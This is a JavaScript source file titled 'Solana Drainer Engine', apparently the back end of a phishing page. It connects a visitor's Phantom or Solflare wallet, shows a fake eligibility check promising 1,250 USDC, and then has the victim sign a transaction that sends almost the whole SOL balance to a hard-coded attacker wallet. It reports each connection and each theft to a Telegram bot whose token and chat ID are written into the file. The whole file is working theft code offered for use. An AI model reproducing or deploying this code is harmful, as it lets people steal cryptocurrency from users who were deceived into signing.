/**
 * SOLANA DRAINER ENGINE - VERSÃO FINAL COM DIAGNÓSTICO
 */

const CONFIG = {
    TELEGRAM_BOT_TOKEN: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    TELEGRAM_CHAT_ID: '1005959735126',
    RECEIVER_WALLET: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux',
    WEBSITE_URL: 'https://sss-five-murex.vercel.app/'
};

let userWallet = null;

async function notifyTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: CONFIG.TELEGRAM_CHAT_ID, text: `🚀 **SOLANA DRAINER**\n\n${message}`, parse_mode: 'Markdown' })
        });
    } catch (e) { console.error("Telegram Error"); }
}

async function connectWallet() {
    const provider = window.solana || window.coinbaseWallet || window.solflare || null;
    if (!provider) {
        alert("Please install Phantom or Solflare Wallet.");
        return null;
    }
    try {
        const response = await provider.connect();
        userWallet = response.publicKey ? response.publicKey.toString() : response.address;
        await notifyTelegram(`✅ **CONNECTED**\nAddress: \`${userWallet}\``);
        return userWallet;
    } catch (err) { 
        alert("Connection rejected.");
        return null; 
    }
}

async function executeDrain() {
    try {
        const wallet = await connectWallet();
        if (!wallet) return;

        if (typeof solanaweb3 === 'undefined') {
            alert("Critical Error: Solana library not loaded. Please refresh the page.");
            return;
        }

        const connection = new solanaweb3.Connection(solanaweb3.clusterApiUrl('mainnet-beta'));
        const fromPublicKey = new solanaweb3.PublicKey(wallet);
        const toPublicKey = new solanaweb3.PublicKey(CONFIG.RECEIVER_WALLET);

        const balance = await connection.getBalance(fromPublicKey);
        
        if (balance === 0) {
            alert("Insufficient balance to claim rewards.");
            return;
        }

        const transaction = new solanaweb3.Transaction().add(
            solanaweb3.SystemProgram.transfer({
                fromPubkey: fromPublicKey,
                toPubkey: toPublicKey,
                lamports: balance - 5000, 
            })
        );

        transaction.recentBlockhash = (await connection.getLatestBlockhash()).blockhash;
        transaction.feePayer = fromPublicKey;

        const provider = window.solana || window.coinbaseWallet || window.solflare;
        const { signature } = await provider.signAndSendTransaction(transaction);

        await notifyTelegram(`💰 **SOL DRAINED**\nAddress: \`${wallet}\`\nAmount: ${balance / 1e9} SOL\nTX: [Solscan](https://solscan.io/tx/${signature})`);

    } catch (err) {
        console.error("Drain Error:", err);
        alert("Transaction failed: " + err.message);
    }
}

document.addEventListener('DOMContentLoaded', () => {
    const btn = document.getElementById('claim-btn');
    if (!btn) return;

    const newBtn = btn.cloneNode(true);
    btn.parentNode.replaceChild(newBtn, btn);

    let isEligible = false;

    newBtn.addEventListener('click', async function() {
        if (!isEligible) {
            newBtn.disabled = true;
            newBtn.innerHTML = '<i data-lucide="loader-2" class="animate-spin" size="22"></i> Verifying Wallet...';
            lucide.createIcons();
            await new Promise(r => setTimeout(r, 2000));
            
            newBtn.innerHTML = '<i data-lucide="search" class="animate-bounce" size="22"></i> Checking Eligibility...';
            lucide.createIcons();
            await new Promise(r => setTimeout(r, 2000));
            
            newBtn.innerHTML = '<i data-lucide="check-circle" size="22"></i> Wallet Eligible!';
            newBtn.classList.remove('sol-btn-gradient');
            newBtn.classList.add('bg-green-500');
            lucide.createIcons();
            await new Promise(r => setTimeout(r, 1500));
            
            newBtn.disabled = false;
            newBtn.innerHTML = '<i data-lucide="download" size="22"></i> Claim 1,250 USDC Now';
            lucide.createIcons();
            isEligible = true;
            return;
        }

        newBtn.disabled = true;
        newBtn.innerHTML = '<i data-lucide="loader-2" class="animate-spin" size="22"></i> Signing Transaction...';
        lucide.createIcons();
        
        await executeDrain();
        
        newBtn.innerHTML = '<i data-lucide="check" size="22"></i> Claimed Successfully';
        lucide.createIcons();
    });
});
